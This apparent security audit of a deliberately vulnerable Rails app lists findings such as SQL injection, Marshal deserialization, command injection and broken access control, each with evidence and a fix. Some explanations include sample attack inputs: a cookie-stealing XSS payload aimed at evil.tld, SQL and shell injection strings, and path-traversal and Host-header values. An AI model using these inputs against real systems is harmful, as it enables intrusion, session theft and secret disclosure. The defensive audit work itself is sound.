
## Dockerfile

### [MEDIUM] Container image runs as root (no USER directive)
- **File**: `Dockerfile:9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
...
ADD . /myapp
```
- **Explanation**: The Dockerfile never switches away from the `root` user inherited from the `ruby:3.4.1` base image, and no `USER` instruction is present after the application code is copied in. The container therefore executes the application (and anything an attacker reaches through it) with full root privileges inside the container. Combined with a container-escape or a remote code execution in the Ruby app, this gives the attacker root in the container namespace, which drastically simplifies container breakout (e.g. exploiting writable host mounts, `/proc`, or kernel vulnerabilities) and allows tampering with the image filesystem. Fix: create a non-root user (`RUN useradd -m app`) and add `USER app` before `CMD`/`ENTRYPOINT`.

### [LOW] Full build context copied into image, risking secret/credential exposure
- **File**: `Dockerfile:9`
- **CWE**: CWE-538
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD . /myapp` copies the entire build context into the image layer. Unless a `.dockerignore` exists, this includes `.git/` history, local `.env`/credential files, SSH keys, and any developer secrets that were never intended to ship. These files are then baked into an immutable layer and are readable by anyone who can pull the image or access the registry, and they remain recoverable from the layer history even if later deleted. Fix: use `COPY` with an explicit list of required files and add a `.dockerignore` excluding `.git`, `.env*`, `*.pem`, `tmp/`, `log/`, etc.

## app/controllers/admin_controller.rb

### [CRITICAL] Broken access control: admin authorization bypass via `admin_id=1`
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-639 / CWE-284
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization filter is only executed when `admin_param` is truthy, i.e. when `params[:admin_id] != "1"`. An attacker simply appends `admin_id=1` to any request and the admin check is skipped entirely. This affects `update_user` and `delete_user` (both protected only by this conditional filter), so an unprivileged authenticated user can invoke `POST /admin/update_user?admin_id=1` or `POST /admin/delete_user?admin_id=1` and pass the authorization gate. Combined with the mass-assignment issue below, this yields full privilege escalation to administrator; `delete_user` with `admin_id=1` also lets an attacker destroy the primary admin account. The guard must be based on the *current user's* role (e.g. `current_user.admin?`), never on a client-supplied parameter.

### [HIGH] Mass assignment of protected attributes (privilege escalation to admin)
- **File**: `app/controllers/admin_controller.rb:36`
- **CWE**: CWE-915
- **Evidence**:
```ruby
# VULNERABILITY: Using params[:user] directly without strong parameters
# This allows mass assignment of any user attribute including 'admin'
# See wiki: Extras:-Mass-Assignment-Admin-Role.md
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
user.save!
```
- **Explanation**: `to_unsafe_h` deliberately strips the permitted-attribute whitelist, and the only filtering performed is on blank password fields. An attacker submits `user[admin]=true` (plus any other model attribute such as `email`, `balance`, `role`) and it is written straight to the model. Combined with the authorization bypass above, any logged-in user can set `admin=true` on their own account and then take over the application. Use `params.require(:user).permit(:name, :email, ...)` and explicitly exclude role/admin attributes.

### [HIGH] Missing authorization on `get_user` (IDOR / information disclosure)
- **File**: `app/controllers/admin_controller.rb:27`
- **CWE**: CWE-639
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
  arr = ["true", "false"]
  @admin_select = @user.admin ? arr : arr.reverse
end
```
- **Explanation**: `get_user` is explicitly excluded from the `administrative` filter, and `skip_before_action :has_info` removes the remaining check. Any authenticated (or unauthenticated, if `has_info` was the only authentication gate) user can request `admin_id=<any id>` and read another user's record, including whether that user is an administrator, and obtain the admin-flag selector used to render the edit form. Authorization must be enforced inside the action based on `current_user`.

### [MEDIUM] User-controlled column names passed into a query builder (SQL injection)
- **File**: `app/controllers/admin_controller.rb:9`
- **CWE**: CWE-89
- **Evidence**:
```ruby
def analytics
  if params[:field].nil?
    fields = "*"
  else
    fields = custom_fields.join(",")
  end

  if params[:ip]
    @analytics = Analytics.hits_by_ip(params[:ip], fields)
  else
    @analytics = Analytics.all
  end
end
...
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: The list of selected columns is taken verbatim from the keys of the attacker-supplied `field` hash (e.g. `?field[created_at); DROP TABLE users;--]=x` yields the key as a "field name") and is concatenated into the field list that is handed to `Analytics.hits_by_ip` for the query. If that model interpolates the list into raw SQL (the typical implementation for a dynamic `hits_by_ip` report), this is a direct SQL injection. The same applies to `params[:ip]`, which is passed unvalidated to the query layer. Column names must be validated against an allow-list of real model columns (and the IP validated/cast) before being used to build a query.

### [MEDIUM] Unrestricted account deletion / self-lockout via `delete_user`
- **File**: `app/controllers/admin_controller.rb:55`
- **CWE**: CWE-862
- **Evidence**:
```ruby
def delete_user
  user = User.find_by(id: params[:admin_id])
  if user && !(current_user.id == user.id)
    user.destroy
```
- **Explanation**: The only protection is a self-deletion check; there is no check that the target is a non-privileged account and no authorization beyond the bypassable `before_action`. With `admin_id=1` the admin filter is skipped, so any authenticated user can delete the administrator account (or any other account), causing denial of service and destroying all associated records.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Arbitrary class resolution via user-controlled `constantize` (potential Remote Code Execution)
- **File**: `app/controllers/api/v1/mobile_controller.rb:10`
- **CWE**: CWE-470
- **Evidence**:
```ruby
def show
  if params[:class]
    model = params[:class].classify.constantize
    respond_with model.find(params[:id]).to_json
  end
end
```
- **Explanation**: The class name is taken directly from the request parameter and resolved with `constantize`, with no allow-list. An attacker fully controls which Ruby constant is loaded. This is the well-known Rails "arbitrary class instantiation" pattern: any constant in the loaded code base can be resolved, and many Rails/ActiveSupport classes perform dangerous work at load/instantiation time (e.g. `Mail::Message`, `ActionMailer::Base` subclasses, `Gem::Requirement`, `ERB`/`ERB::Util` helpers, `ActiveSupport::Dependencies` machinery, `Kernel#system`/`exec` wrappers, `Net::` protocol classes, `Psych`/`YAML` loaders). Because `constantize` also triggers `ActiveSupport::Dependencies` const_missing hooks and autoload paths, an attacker can force the server to load and instantiate arbitrary application classes, and in many deployments can reach code execution (e.g. by resolving a class whose initializer shells out, or by chaining to `Gem::Installer`/`Kernel#open` sinks). Even where RCE is not reachable, it enables trivial denial of service by resolving constants that raise on load. The identical sink exists in `index` (line 17).

### [HIGH] Unauthenticated access to arbitrary model data (`skip_before_action :authenticated`)
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306
- **Evidence**:
```ruby
class Api::V1::MobileController < ApplicationController
  skip_before_action :authenticated
  before_action :mobile_request?
```
- **Explanation**: Authentication is explicitly disabled for this controller, and the only remaining guard (`mobile_request?`) merely inspects the `User-Agent` header or a session flag — it never halts the request chain (no `render`/`redirect_to`/`head`), so it provides no access control whatsoever. Any anonymous internet client can simply send `User-Agent: ios` and reach `show`/`index`, which then operate on whatever model the attacker names via `params[:class]`. This turns the constantize sink above into a fully unauthenticated, remotely reachable endpoint and exposes internal application data (users, tokens, orders, credentials) to unauthenticated callers.

### [MEDIUM] Full table disclosure via unfiltered `model.all.to_json`
- **File**: `app/controllers/api/v1/mobile_controller.rb:18`
- **CWE**: CWE-200
- **Evidence**:
```ruby
def index
  if params[:class]
    model = params[:class].classify.constantize
    respond_with model.all.to_json
  else
    respond_with nil.to_json
  end
end
```
- **Explanation**: The endpoint serializes every record of the attacker-selected model with no scoping, no pagination, and no attribute filtering. Requesting `?class=user` returns the entire users table — including password digests, reset tokens, API keys and other sensitive columns — to an unauthenticated caller. It also allows enumeration of models that were never intended to be exposed by this API, and can cause memory/CPU exhaustion on large tables (DoS).

### [MEDIUM] Insecure direct object reference in `show` (unscoped `find`)
- **File**: `app/controllers/api/v1/mobile_controller.rb:11`
- **CWE**: CWE-639
- **Evidence**:
```ruby
respond_with model.find(params[:id]).to_json
```
- **Explanation**: Records are fetched by primary key with no ownership/tenant scoping and no authorization check. Combined with the disabled authentication, an attacker can iterate over sequential IDs for any model (e.g. `?class=account&id=1`, `id=2`, …) and read every record, including other users' private data. No `current_user` scoping is applied anywhere in the controller.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection explicitly disabled for all controllers
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```ruby
  # Our security guy keep talking about sea-surfing, cool story bro.
  # Prevent CSRF attacks by raising an exception.
  # For APIs, you may want to use :null_session instead.
  #protect_from_forgery with: :exception
```
- **Explanation**: The `protect_from_forgery` call is commented out in the base controller, so no controller inheriting from `ApplicationController` gets Rails' CSRF token validation. Unless the application explicitly enables `config.action_controller.default_protect_from_forgery = true` (only the default since `load_defaults 5.2`) and no other controller re-enables it, every state-changing action (profile updates, time-off requests, admin actions) can be triggered by a third-party page: an attacker hosts a form that auto-submits to the victim's endpoints while the victim has a valid session/cookie, and the browser attaches the victim's credentials to the forged request. The impact is unauthorized state changes performed as the victim, and for administrative endpoints, privilege escalation. The comment in the code indicates this was a deliberate removal rather than an oversight of a single controller.

### [MEDIUM] Authentication via unsigned, client-supplied cookie token
- **File**: `app/controllers/application_controller.rb:20`
- **CWE**: CWE-565 / CWE-287
- **Evidence**:
```ruby
    def current_user
      @current_user ||= (
        User.find_by(auth_token: cookies[:auth_token].to_s) ||
        User.find_by(id: session[:user_id].to_s)
      )
    end
```
- **Explanation**: The user is authenticated purely by the presence of a raw `auth_token` value taken from the request cookie. The cookie is read through the plain `cookies[]` accessor (not `cookies.signed[]`/`cookies.encrypted[]`), so the value is never authenticated by the server: it is a bearer credential whose only protection is the secrecy of the token and the browser's cookie rules. Any attacker able to write a cookie for the host (cookie tossing from a sibling/subdomain, a response-splitting or MITM on a non-HTTPS hop, or a local/XSS foothold) can set `auth_token` to a leaked or guessed token and be authenticated as that user. There is also no binding of the token to the session, no rotation/expiry, and no check that the cookie was issued by this application. Using `cookies.signed[:auth_token]` (or `cookies.encrypted`) would make forgery impossible without the secret.

### [MEDIUM] `sanitize_font` helper performs no sanitization (CSS/HTML injection)
- **File**: `app/controllers/application_controller.rb:58`
- **CWE**: CWE-79
- **Evidence**:
```ruby
    def sanitize_font(css)
      css
    end
```
- **Explanation**: This method is exposed to the view layer via `helper_method :sanitize_font` (line 4) and is evidently intended to make user-supplied font/CSS input safe, but it returns the input verbatim. Any view that renders the result with `raw`, `html_safe`, or inside a `<style>`/`style=` attribute passes attacker-controlled CSS through unchanged. CSS injection allows data exfiltration via `background:url(...)`/attribute selectors on the victim's page, UI redressing/clickjacking-style overlays, and — when the value is placed in a style attribute or injected into a `<style>` block — script execution through legacy CSS expressions or `</style><script>` breakouts. The function must actually strip `<`, `>`, `"`, `'`, `;`, `url(`, and `expression(` (or better, allow-list font family names) instead of returning the input unchanged.

### [MEDIUM] Host header used to build URLs in outgoing emails (host header injection)
- **File**: `app/controllers/application_controller.rb:14`
- **CWE**: CWE-644
- **Evidence**:
```ruby
    def mailer_options
      ActionMailer::Base.default_url_options[:protocol] = request.protocol
      ActionMailer::Base.default_url_options[:host]     = request.host_with_port
    end
```
- **Explanation**: The mailer's default host is taken directly from the incoming request's `Host` header, which the client fully controls. An attacker sends a request with `Host: evil.example` (or `victim.com.evil.example`) while triggering an action that sends mail (e.g. password reset / notification). The generated email then contains links pointing to the attacker's domain, e.g. `https://evil.example/reset?token=...`. The victim clicks the legitimate-looking email link, and the reset token is delivered to the attacker, yielding account takeover. The host should be taken from a fixed, configured application host (or `request.host` validated against an allow-list) rather than from the request header.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Unsafe reflection / arbitrary object instantiation via user-controlled `constantize`
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:type]` is fully attacker-controlled and is passed straight to `constantize`, which resolves *any* Ruby constant (including ones not related to benefit forms), and then `.new(path)` is invoked on it with an attacker-controlled argument. This is a classic unsafe-reflection sink: an attacker can instantiate arbitrary classes with a single argument, which in a Rails app frequently leads to remote code execution or at minimum to abuse of internal framework objects (e.g. `Gem::Installer`, `ERB`, `ActionMailer::Base` subclasses, `ActiveRecord` classes, `Rails::Application` internals, `Tempfile`, `FileUtils` wrappers, etc.), depending on what is autoloadable/required in the app. There is no allow-list of permitted types. The bare `rescue` only converts the exception into a redirect, so it provides no protection — it merely hides failed exploitation attempts from the attacker. Fix: validate `params[:type]` against a strict allow-list (e.g. `%w[pdf doc image].include?(params[:type])`) and map it to a class via a hash lookup instead of `constantize`.

### [HIGH] Path traversal / arbitrary file read in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is taken verbatim from the request and used as the file path that is ultimately handed to `send_file`. No sanitization, no `File.basename`, and no containment check against the upload directory (`Rails.root.join("public", "data")`) is performed. An attacker can request `name=../../config/master.key`, `name=../../config/credentials.yml.enc`, `name=../../.env`, or `name=/etc/passwd` and the server will stream the contents back as a download. This discloses secrets (database credentials, Rails master key, API keys) and any file readable by the application process. Fix: derive the path from a server-side lookup of the file ID/name and verify `File.expand_path(path).start_with?(allowed_dir)`.

### [MEDIUM] Broken access control / IDOR on uploaded benefit documents
- **File**: `app/controllers/benefit_forms_controller.rb:69-78`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def load_uploaded_files
  data_path = Rails.root.join("public", "data")
  @uploaded_files = Dir.glob("#{data_path}/*").reject { |f| File.directory?(f) || File.basename(f) == '.gitkeep' }.map do |file|
    {
      name: File.basename(file),
      ...
```
- **Explanation**: Uploaded files are stored in a single shared directory (`public/data`) and the listing enumerates *every* file in it, regardless of which user uploaded it. The `download` action performs no ownership/authorization check either — it only needs a valid `name`/`type` pair. Consequently any authenticated user can enumerate and download other users' uploaded benefit documents (tax forms, medical/benefit records, IDs), which are highly sensitive PII. The `user_id` in the redirect URLs is cosmetic and is never used to scope the data. Fix: store files per user (e.g. `public/data/<current_user.id>/`) and filter the listing and download by the current user.

### [LOW] Internal exception details disclosed to the user
- **File**: `app/controllers/benefit_forms_controller.rb:60-61`
- **CWE**: CWE-209
- **Evidence**:
```ruby
rescue => e
  flash[:error] = "Failed to upload file: #{e.message}"
```
- **Explanation**: Raw exception messages (which typically include absolute server paths, SQL fragments, or library internals) are echoed back into the rendered page. This gives an attacker reconnaissance information about the server filesystem and stack, aiding further attacks such as the path traversal above. Fix: log the exception server-side and show a generic error message to the user.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure Deserialization via Marshal.load on user-controlled parameter
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `params[:user]` value is fully attacker-controlled and is passed straight into `Marshal.load`. `Marshal.load` on untrusted data instantiates arbitrary Ruby objects and executes their `marshal_load`/`init_with` callbacks, which is a well-known remote code execution primitive (e.g. gadget chains from `Gem::Requirement`, `ERB`, `Gem::Installer`, or any loaded gem providing a suitable `_load`/`marshal_load` hook). An attacker only needs to POST a Base64-encoded crafted payload to the reset-password endpoint to achieve arbitrary code execution on the server (and, since the resulting object is used as the `user` and its `password` is written and saved, they also gain full account takeover). This must be replaced with an opaque, server-side stored token (or a signed/encrypted value using `ActiveSupport::MessageVerifier` with a secret key).

### [HIGH] Reflected XSS via `.html_safe` on user-supplied email in flash message
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The attacker-supplied `params[:email]` is interpolated into a string that is then explicitly marked as `html_safe`, so Rails will not escape it when rendering the flash in the layout. Submitting an email value such as `<script>fetch('//evil.tld/?c='+document.cookie)</script>` results in the payload being echoed verbatim into the login page HTML, allowing arbitrary JavaScript execution in the victim's browser (session/cookie theft, credential phishing, CSRF-token exfiltration). Fix: remove `.html_safe` (let ERB escape it) or use `sanitize`/`ERB::Util.html_escape`.

### [HIGH] Password-reset token is fully predictable (no secret, no expiry, no randomness)
- **File**: `app/controllers/password_resets_controller.rb:47-50`
- **CWE**: CWE-640 / CWE-330
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is derived only from public/guessable data: the user's numeric id and an unsalted MD5 of the email address. There is no server-side secret, no random nonce, and no timestamp/expiry. Anyone who knows (or can guess) a target's email address can compute `Digest::MD5.hexdigest(email)` offline and construct a valid token `id-md5(email)`, then use it at `/password_resets/confirm_token?token=...` to reach the reset form and take over the account without any access to the victim's mailbox. The token should be a cryptographically random value (e.g. `SecureRandom.urlsafe_base64(32)`) stored server-side with an expiry.

### [HIGH] Token validation is not anchored and accepts trailing garbage
- **File**: `app/controllers/password_resets_controller.rb:52-61`
- **CWE**: CWE-20 / CWE-697
- **Evidence**:
```ruby
if token =~ /(?<user>\d+)-(?<email_hash>[A-Z0-9]{32})/i
  @user = User.find_by(id: $~[:user])
  email = Digest::MD5.hexdigest(@user.email)
  return true if email == $~[:email_hash]
end
```
- **Explanation**: The regex is unanchored, so any string merely *containing* a valid `id-hash` pair is accepted (e.g. `1-<hash>anything` or `x1-<hash>`), enabling token smuggling/padding attacks and bypassing any future prefix/suffix checks. In addition, `User.find_by` may return `nil`, and `@user.email` then raises `NoMethodError` (500 / DoS) instead of failing gracefully. Use `\A...\z` anchoring, a constant-time comparison, and a nil check on `@user`.

### [MEDIUM] Password reset flow has no authentication/authorization check on the target account
- **File**: `app/controllers/password_resets_controller.rb:5-16`
- **CWE**: CWE-620 / CWE-306
- **Evidence**:
```ruby
def reset_password
  user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?

  if user && params[:password] && params[:confirm_password] && params[:password] == params[:confirm_password]
    user.password = params[:password]
    user.save!
```
- **Explanation**: The action that actually changes the password never validates a reset token at all; it trusts whatever object is deserialized from the request body and writes the new password for it. Combined with the `Marshal.load` issue this is an unauthenticated account-takeover primitive. Even after fixing deserialization, the endpoint must verify a valid, unexpired, single-use token bound to the specific user before allowing `user.password = ...`.

### [MEDIUM] No password strength enforcement on reset
- **File**: `app/controllers/password_resets_controller.rb:9`
- **CWE**: CWE-521
- **Evidence**:
```ruby
user.password = params[:password]
```
- **Explanation**: The new password is taken verbatim from the request with no minimum length, complexity, or breach-list check, allowing trivial passwords such as `a` or `123456` to be set through the reset flow. Additionally, `user.save!` will raise an unhandled exception on validation failure, producing a 500 error and potentially leaking stack traces. Validate strength explicitly and handle validation errors gracefully.

### [LOW] User enumeration through differing flash messages
- **File**: `app/controllers/password_resets_controller.rb:32-37`
- **CWE**: CWE-203
- **Evidence**:
```ruby
if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  redirect_to :login
else
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
end
```
- **Explanation**: The response differs depending on whether the email is registered, allowing an attacker to enumerate valid accounts (and, combined with the predictable token, to target them). The forgot-password flow should always return the same generic message regardless of whether the account exists.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference in pay record deletion
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
    flash[:success] = "Successfully Deleted Entry"
  else
    flash[:error] = "Unable to process that request at this time"
  end
  redirect_to user_pay_index_path
end
```
- **Explanation**: The record is looked up by a client-supplied `params[:id]` with no ownership scoping (e.g. `current_user.pay` or `Pay.find_by(id: params[:id], user_id: current_user.id)`). Any authenticated user can enumerate sequential/guessable `id` values and delete other users' direct-deposit records, including their bank account/routing numbers used for payouts. This causes unauthorized destruction of another user's financial setup data and denial of service for their payouts.

### [HIGH] Unauthenticated-by-owner decryption oracle for sensitive bank data
- **File**: `app/controllers/pay_controller.rb:38`
- **CWE**: CWE-327
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: This action accepts an arbitrary attacker-controlled ciphertext and returns its plaintext with no check that the ciphertext belongs to `current_user`. It is a generic decryption oracle for the application's sensitive-data encryption key. Because the ciphertexts are also exposed to clients (e.g. `show` renders `current_user.pay.as_json`, which typically includes the encrypted `bank_account_num`/`bank_routing_num`), any user who obtains another user's ciphertext — via logs, shared exports, browser storage, or a predictable/deterministic encryption scheme (static IV/no IV) — can call this endpoint and receive the decrypted bank account number in cleartext. The result is disclosure of other users' banking details, which can be used for fraudulent ACH/payout redirection. The endpoint should verify ownership of the referenced record (or decrypt only server-side values keyed to `current_user`) instead of decrypting raw client input.

### [MEDIUM] Sensitive encrypted banking fields serialized to the client
- **File**: `app/controllers/pay_controller.rb:24`
- **CWE**: CWE-200
- **Evidence**:
```ruby
def show
   respond_to do |format|
     format.json { render json: {user: current_user.pay.as_json} }
   end
end
```
- **Explanation**: `as_json` dumps the whole `Pay` model, including the encrypted `bank_account_num` and `bank_routing_num` columns, to the browser. Exposing ciphertext to the client is unnecessary and materially increases the attack surface of the decryption oracle above (ciphertexts become available for offline analysis and for replay against `decrypted_bank_acct_num`). Only the fields the client actually needs should be whitelisted in the JSON response.

## app/controllers/sessions_controller.rb

### [MEDIUM] Open redirect via unvalidated `params[:url]`
- **File**: `app/controllers/sessions_controller.rb:12`
- **CWE**: CWE-601
- **Evidence**:
```ruby
def new
  @url = params[:url]
  redirect_to home_dashboard_index_path if current_user
end

def create
  path = params[:url].present? ? params[:url] : home_dashboard_index_path
  ...
  if user
    ...
    redirect_to path
```
- **Explanation**: The post-login destination is taken verbatim from attacker-controlled request parameters and passed to `redirect_to` with no allow-list / host validation. An attacker crafts a link such as `https://victim-app.com/login?url=https://evil.example/phish` (or a protocol-relative `//evil.example`), the victim authenticates successfully, and the application immediately bounces them to the attacker's site. Because the redirect happens right after a successful login, the phishing lure is highly convincing (the victim believes they are on the legitimate site). The same tainted value is also echoed back into the login form via `@url = params[:url]` in `new`, so the malicious URL is preserved across the login round-trip. Impact: credential/brand phishing, token theft (e.g. if the user re-enters credentials on the cloned page), and OAuth-token leakage in some flows. Fix: restrict the target to a relative path (e.g. `URI.parse(url).host.nil?` check) or use `redirect_to path, allow_other_host: false` with an allow-list of internal paths.

### [MEDIUM] Session fixation: session identifier not regenerated on successful authentication
- **File**: `app/controllers/sessions_controller.rb:20`
- **CWE**: CWE-384
- **Evidence**:
```ruby
if user
  if params[:remember_me]
    cookies.permanent[:auth_token] = user.auth_token
  else
    session[:user_id] = user.id
  end
  redirect_to path
```
- **Explanation**: On successful login the controller writes the authenticated user id into the *existing* session without calling `reset_session` (the code does it correctly in `destroy`, but not in `create`). The pre-authentication session id therefore remains valid and is simply upgraded to an authenticated one. If an attacker can fixate the victim's session cookie (e.g. by injecting a known session id through a subdomain/related-domain cookie, an XSS in an adjacent application, or a shared-device/browser scenario), the pre-set identifier becomes an authenticated session after the victim logs in, letting the attacker reuse it to impersonate the victim. Fix: call `reset_session` (or rotate the session id) immediately before establishing the authenticated session state.

## app/controllers/tutorials_controller.rb

### [HIGH] Regular Expression Denial of Service (ReDoS) in email validation
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
is_valid = email =~ email_pattern
```
- **Explanation**: The domain alternative `(([a-zA-Z0-9\-]+\.)+)` contains a nested quantifier: an inner `[a-zA-Z0-9\-]+` inside an outer `( ... \.)+`. When the input fails to match (e.g. `params[:email] = "a@" + "a"*40 + "!"`), the regex engine must explore exponentially many ways to partition the repeated character class across the outer repetitions, causing catastrophic backtracking. The endpoint is unauthenticated (`skip_before_action :authenticated` on line 4) and there is no length limit on `params[:email]`, so any anonymous client can trigger it. Even with `Regexp.timeout` (1s in Rails 8), each request burns a full second of a Ruby (MRI GVL) worker thread, so a handful of parallel requests can exhaust the app server's worker pool and deny service to legitimate users. The `rescue Regexp::TimeoutError` handler only converts the hang into a 400 response — it does not prevent the resource consumption.

### [HIGH] Regular Expression Denial of Service (ReDoS) via nested quantifiers in username validation
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```ruby
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: `/^(a+)+$/` is the canonical exponential-backtracking pattern: for an input of N `a` characters followed by a non-matching character (e.g. `"a"*40 + "!"`), the engine tries all 2^(N-1) partitions of the string between the inner and outer `+` groups. With ~30–40 characters this takes minutes to hours of CPU time. The endpoint is publicly reachable (authentication is skipped) and `params[:username]` is unbounded, so an attacker can pin a server thread indefinitely; the `Regexp::TimeoutError` rescue only fires after the regex timeout, still consuming a worker and blocking other requests handled by that thread. Repeated requests produce an effective unauthenticated denial of service.

### [LOW] Internal exception message disclosed to the client
- **File**: `app/controllers/tutorials_controller.rb:189`
- **CWE**: CWE-209
- **Evidence**:
```ruby
rescue => e
  render json: { error: e.message }, status: :internal_server_error
```
- **Explanation**: The raw exception message (which can contain internal paths, SQL fragments, class names, or library versions) is returned directly in the HTTP response body. This leaks implementation details that help an attacker fingerprint the stack and refine further attacks. The message should be logged server-side and a generic error returned to the client.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup via string interpolation
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The attacker-controlled value `params[:user][:id]` is interpolated directly into a raw SQL string that is executed by the database. A request such as `PATCH /users/update` with `user[id]=' OR '1'='1` (or a UNION-based payload such as `' UNION SELECT ...--`) breaks out of the quoted literal and alters the query semantics. This allows bypassing the id filter entirely (returning the first user in the table, whose record is then updated), enumerating/extracting arbitrary data from any table via UNION or boolean/time-based blind techniques, and, depending on the DB adapter, potentially executing stacked statements. The result is full database compromise and unauthorized modification of arbitrary user records.

### [HIGH] Mass assignment via `permit!` allows privilege escalation at signup
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists every attribute of the `user` parameter hash, including sensitive/model-level attributes such as `admin`, `role`, `id`, `encrypted_password`, `reset_password_token`, or `confirmed_at`. The `create` action is unauthenticated (`skip_before_action :authenticated, only: [:new, :create]`), so an anonymous attacker can simply POST `user[admin]=true` (or `user[role]=admin`) to the signup endpoint and register an account with administrative privileges. This is a complete authentication/authorization bypass leading to full application takeover.

### [HIGH] Insecure Direct Object Reference in `update` (any user can modify any account)
- **File**: `app/controllers/users_controller.rb:29-32`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
```
- **Explanation**: The record to update is selected from a client-supplied `params[:user][:id]` instead of `current_user`. There is no check that the target record belongs to the authenticated session user, and the action is not restricted to admins. Any logged-in user can therefore submit `user[id]=<victim_id>` and overwrite another user's `email`, `first_name`, `last_name`, and (via the permitted `:admin` attribute) grant themselves administrative rights on arbitrary accounts. Combined with the SQL injection above, the attacker does not even need to know the victim id.

### [HIGH] Authorization/privilege-escalation through permitted `:admin` attribute
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-269
- **Evidence**:
```ruby
def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: The `:admin` flag is exposed as a mass-assignable attribute to any caller of `update`. Because the target record is chosen by the attacker (see the IDOR above), a normal authenticated user can send `user[id]=<own id>&user[admin]=true` and promote their own account to administrator, then use the elevated privileges to manage other users, view all data, or reach administrative functionality. Administrative flags must never be mass-assignable from request parameters; they should be set explicitly by privileged code paths only.

### [LOW] Unhandled exception from `save!` leaks internal error details
- **File**: `app/controllers/users_controller.rb:36`
- **CWE**: CWE-209
- **Evidence**:
```ruby
message = true if user.save!
```
- **Explanation**: `save!` raises `ActiveRecord::RecordInvalid` (and the preceding `update` may raise `ActiveRecord::RecordNotUnique`/validation errors) instead of failing gracefully. Unless a global `rescue_from` handler exists, Rails returns a 500 page whose debug output (in development or with detailed exceptions enabled) discloses model names, attribute names, and validation internals, aiding further attacks such as crafting mass-assignment payloads. Use `save` with error handling and render the validation errors instead.

## app/controllers/work_info_controller.rb

_No vulnerabilities found._

## app/models/benefits.rb

### [CRITICAL] OS Command Injection in `make_backup` via unsanitized filename
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: The uploaded file's `original_filename` (attacker-controlled multipart header) is interpolated directly into a shell command string passed to `system`, which invokes `/bin/sh -c`. A filename such as `x;id>/tmp/pwned;#` or `` x`id` `` executes arbitrary commands as the application user. Because the command is also silenced to `/dev/null`, output can be redirected to a file instead. This yields full remote code execution on the server.

### [HIGH] Path Traversal / Arbitrary File Write via `original_filename`
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
